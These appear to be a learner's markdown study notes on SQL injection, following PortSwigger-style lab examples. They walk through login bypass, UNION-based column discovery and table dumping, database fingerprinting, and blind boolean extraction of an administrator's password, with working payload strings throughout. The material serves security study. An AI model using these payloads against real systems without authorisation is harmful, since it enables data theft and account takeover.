# SQL Injections

You can check whether backend is vulnerable to sql injection via sending symbol **'** as a query

If you receive *Internal Server Error* try to inject

## Retrieving hidden data

Having website

https://insecure-website.com/products?category=Gifts

We have a normal query

> *SELECT * FROM products WHERE category = 'Gifts' AND released = 1*

> *SELECT * FROM products WHERE category = 'PASTE YOUR CODE HERE' AND released = 1*

We want to access to restricted data i.e with no specification for "released" with commenting section starting with **'** 

https://insecure-website.com/products?category=Gifts'--

*--* is a comment indicator and ignores all the other instructions sent in the query

> *SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1*

Another way is to use +OR+1=1-- which is just *TRUE*. We do that with closing the string of your
data input with **'** symbol

https://insecure-website.com/products?category=Gifts'+OR+1=1--

You can insert **'+OR+1=1--** right after **=** in the URL

The following query is

> *SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1*

**Beware of using 1=1 with DELETE or UPDATE queries due to accident data loss**

## Subverting application logic

Imagine we have a form of login which is checked via following sql query:

> *SELECT * FROM users WHERE username = 'wiener' AND password = 'bluecheese'*

Instead of the word "wiener" can be inserted **administrator'--** which leads the server to ignore 
password validation. Same works with **any' or 1=1 --**

> *SELECT * FROM users WHERE username = 'administrator'--' AND password = ''*

## SQL injection UNION attacks

The keyword **UNION** enables you to execute many **SELECT** queries and append result to original query

SELECT a, b FROM table1 UNION SELECT c, d FROM table2

This SQL query returns a single result set with two columns, containing values from columns **a** and **b** in **table1** and columns **c** and **d** in **table2**.

For a UNION query to work, two key requirements must be met:

1. The individual queries must return the same number of columns.
2. The data types in each column must be compatible between the individual queries.

To carry out a SQL injection UNION attack, make sure that your attack meets these two requirements. This normally involves finding out:

1. How many columns are being returned from the original query.
2. Which columns returned from the original query are of a suitable data type to hold the results from the injected query.

### Determining the number of columns required

To determine how many columns there are being returned from the original query there are two methods:

- Iterating over **ORDER BY**

    > *' ORDER BY 1--*
    > *' ORDER BY 2--*
    > *' ORDER BY 3--*
    > etc

When the specified column index exceeds the number of actual columns in the result set, the database returns an error, such as:

> The ORDER BY position number 3 is out of range of the number of items in the select list.

Success of the query can be determined via difference in the responses, you certainly might receive an error message or no return at all

- Submitting over a series of **UNION SELECT** payloads specifying a different number of null values:

    > *' UNION SELECT NULL--*
    > *' UNION SELECT NULL,NULL--*
    > *' UNION SELECT NULL,NULL,NULL--*
    > etc.

If the number of nulls does not match the number of columns, the database returns an error, such as:

> All queries combined using a UNION, INTERSECT or EXCEPT operator must have an equal number of expressions in their target lists.

NULL is convertible to every common data type, so it maximizes the chance that the payload will succeed when the column count is correct.

As with the **ORDER BY** technique success of the query can be determined via difference in the responses, you certainly might receive an error message or no return at all. When the number of nulls matches the number of columns, the database returns an additional row in the result set, containing null values in each column. You might see some additiona content within the response like an extra row on html table. Response might look the same as a response caused by an incorrect number of nulls. You never know but it's worth testing since it's the sense of pentesting.

### Finding columns with a useful data type

The interesting data you're looking for is usually in string form, so it means after you've found the amount of columns db has you
try to ping which column holds the data type you need like in this example for 4 columns:

> *' UNION SELECT 'a',NULL,NULL,NULL--*
> *' UNION SELECT NULL,'a',NULL,NULL--*
> *' UNION SELECT NULL,NULL,'a',NULL--*
> *' UNION SELECT NULL,NULL,NULL,'a'--*

if the data is not compatible (column in index is not string) you'll get an error message like:

>Conversion failed when converting the varchar value 'a' to data type int.

**In *'a'* you check the data type of the column and without '' i.e *a* you look for actual data placed in column with given name.**
**For checking int data type instead of *'a'* any number can be sent like *' UNION SELECT 1337, NULL--***

Otherwise you'll get positive result + additional information

### Using a SQL injection UNION attack to retrieve interesting data

Having determined the number of columns and which columns can hold string data you can retrieve interesting data.

For example:

- The original query returns two columns, both of which can hold string data.
- The injection point is a quoted string within the *WHERE* clause.
- The database contains a table called **users** with the columns **username** and **password**.

So you can retrieve the contents of the **users** table via query:

> *' UNION SELECT username, password FROM users--*

**You certainly need to know the name of the table and the names of the columns of the database you're performing attack on. How? -> [here](#examining-the-database-in-sql-injection-attacks)**

### Retrieving multiple values within a single column

Sometimes query might return only a single column but you want your query to return multiple values in this single column. This can be done via gluing values by using **| |**
and **~** as a separator(optional).

> *' UNION SELECT username || '~' || password FROM users--*

Otherwise you might just sent 2 queries for **username** and **password** separately but there might not be direct correspondence in order so better glue to one column.

## Examining the database in SQL injection attacks

To exploit SQL injection vulnerabilities, it's often necessary to find information about the database. This includes:

1. The type and version of DB
2. The tables and columns the DB contains

### Querying the database type and version

With a **UNION** attack type you can find oud DB version:

> *' UNION SELECT @@version--*

Or as mentioned in [UNION accacks](#sql-injection-union-attacks) you must find a valid string column like here in second position:

> *' UNION SELECT NULL, @@version--*

**The following are some queries to determine the database version for some popular database types:**

| Database type |	Query |
| :--------: | :-------: |
| Microsoft, MySQL | SELECT @@version |
| Oracle | SELECT * FROM v$version |
| PostgreSQL | SELECT version() |

> *' UNION SELECT @@version--*

So the output might look like:

 Microsoft SQL Server 2016 (SP2) (KB4052908) - 13.0.5026.0 (X64)
Mar 18 2018 09:11:49
Copyright (c) Microsoft Corporation
Standard Edition (64-bit) on Windows Server 2016 Standard 10.0 <X64> (Build 14393: ) (Hypervisor) 

**Database-specific syntax**

- For Oracle DB every **SELECT** must specify a table to select from have its **FROM** so if you don't know the name of the table,
you can used built-in one called **dual**. So the query for oracle would look like:

> *' UNION SELECT 'abc','def' FROM dual--*

> *' UNION SELECT BANNER FROM v$version--* or *' UNION SELECT *, NULL FROM v$version--*
or of course:
> *' UNION SELECT BANNER, NULL FROM v$version--*

**BANNER** - is a keyword for information of DB in ORACLE

- For MySQL comment is sent via **#** sign which is total analogue for OracleDB's **--**, which sometimes should be 
changed in URL to **%23** so the browser won't clean it mistakenly, or use **--%20**. **%20** - sign for space.

### Listing the contents of the database

*Most DBs* except *Oracle* have the information schema which provides info about the DB. For example can be queried:

> *SELECT * FROM information_schema.tables*

having returned info about DB tables. Afterwards querying:

> *SELECT * FROM information_schema.columns WHERE table_name = 'Users'*

Returning info about columns of the table that Users that DB contains

**Example:**

This set of queries takes info about 2 specific columns (name and password) from DB:

> *' UNION SELECT table_name, (NULL) FROM **information_schema.tables**--*

**column_name** and **table_name** are reserved names for .self. 

> *' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='specific_t_name'--*

To get to details of the table we specify what columns fo we take from the table:

> *' UNION SELECT specific_column1, specific_column2 FROM specific_t_name--*

For Oracle listing all the tables is done by:

> *SELECT table_name,(NULL) FROM **all_tables***

And column listing via querying:

> *SELECT column_name FROM all_tab_columns WHERE table_name = specific_t_name*

for more examples see cheat sheet: https://portswigger.net/web-security/sql-injection/cheat-sheet

**Knowing information about DB we're now able to perform [UNION attacks](#sql-injection-union-attacks)**

## Blind SQL Injections

Blind SQL injection occurs when application principally is vulnerable to SQL injections but HTTP responses don't contain
the results of the relevant query or useful details about DB errors. So **UNION** aren't as much effective.
So different techniques must be used.

### Exploiting blind SQL injection by triggering conditional responses

Imagine we have an app that uses tracking cookies to gather some analytics. So request to the app include a cookie like this:

> *Cookie: TrackingId=u5YD3PapBcR4lN3e7Tj4*

Cookies can be seen via Inspect window.

When a request containing **Tracking ID** cookie is processed, the app uses SQL query to check whether this is a known user:

> *SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'u5YD3PapBcR4lN3e7Tj4'*

This query is vulnerable to SQLi, but the results of it aren't returned to the user. However, the application behaves differently depending on whether the query returns any data. So if submitted any recognized **TrackingId**, the query returns data with "Welcome back" message.

This behavior is enough to exploit the blind SQLi. Further information can be retrieved by triggering different responses conditionally depending on an injected condition.

For example we have two requests containing the following **TrackingID** cookie values in turn:

>*…xyz' AND '1'='1*
>*…xyz' AND '1'='2*

- The first value causes the query to return results because the injected *AND '1'='1* condition is **TRUE**.
So "Welcome back" is received.

- The second value doesn't return anything due to **FALSE** of *AND '1'='2*

**This allows us to determine the answer to any single injected condition, and extract data one piece at a time**

Another example. suppose there is a table called **users** with the columns **Username** and **Password**, and a user called **Administrator**.
How to check whether **users** table exists:

> *select tracking-id from tracking-table where trackingID = 'some_id' and (select 'x' from users LIMIT 1)='x'--'*

So **'x'** is a random letter that table **users** might have and **LIMIT 1** is just one presense of **'x'** in the table. Anyway with returning **TRUE** we can see that the table exists.

Checking that user **administrator** exists in **users**

> *select tracking-id from tracking-table where trackingID = 'some_id' and (select username from users where username = 'administrator')='administrator'--'*

You can determine the password for this user by sending a series of inputs to test the password one character at a time:

> *xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 'm*

So if we get the "Welcome Back" message, that means first character of the password is greater than **m**

Next we try:

> *xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 't*

And if we don't receive "Welcome back" message, that means that the first character ain't greater than **t**

Eventually, we send the following input, which returns the "Welcome back" message, thereby confirming that the first character of the password is **s**:

> *xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) = 's*

...continue till finding full password.

[Approaching sql injections in Burp Suite](./use_cases_for_burp/#use-case-for-blind-sqli)

**The SUBSTRING function is called SUBSTR on some types of database (Oracle). For more details, see the SQL injection [cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).**

[Approaching sql injections in Burp Suite](./use_cases_for_burp/#use-case-for-repeater-and-sql-injections)
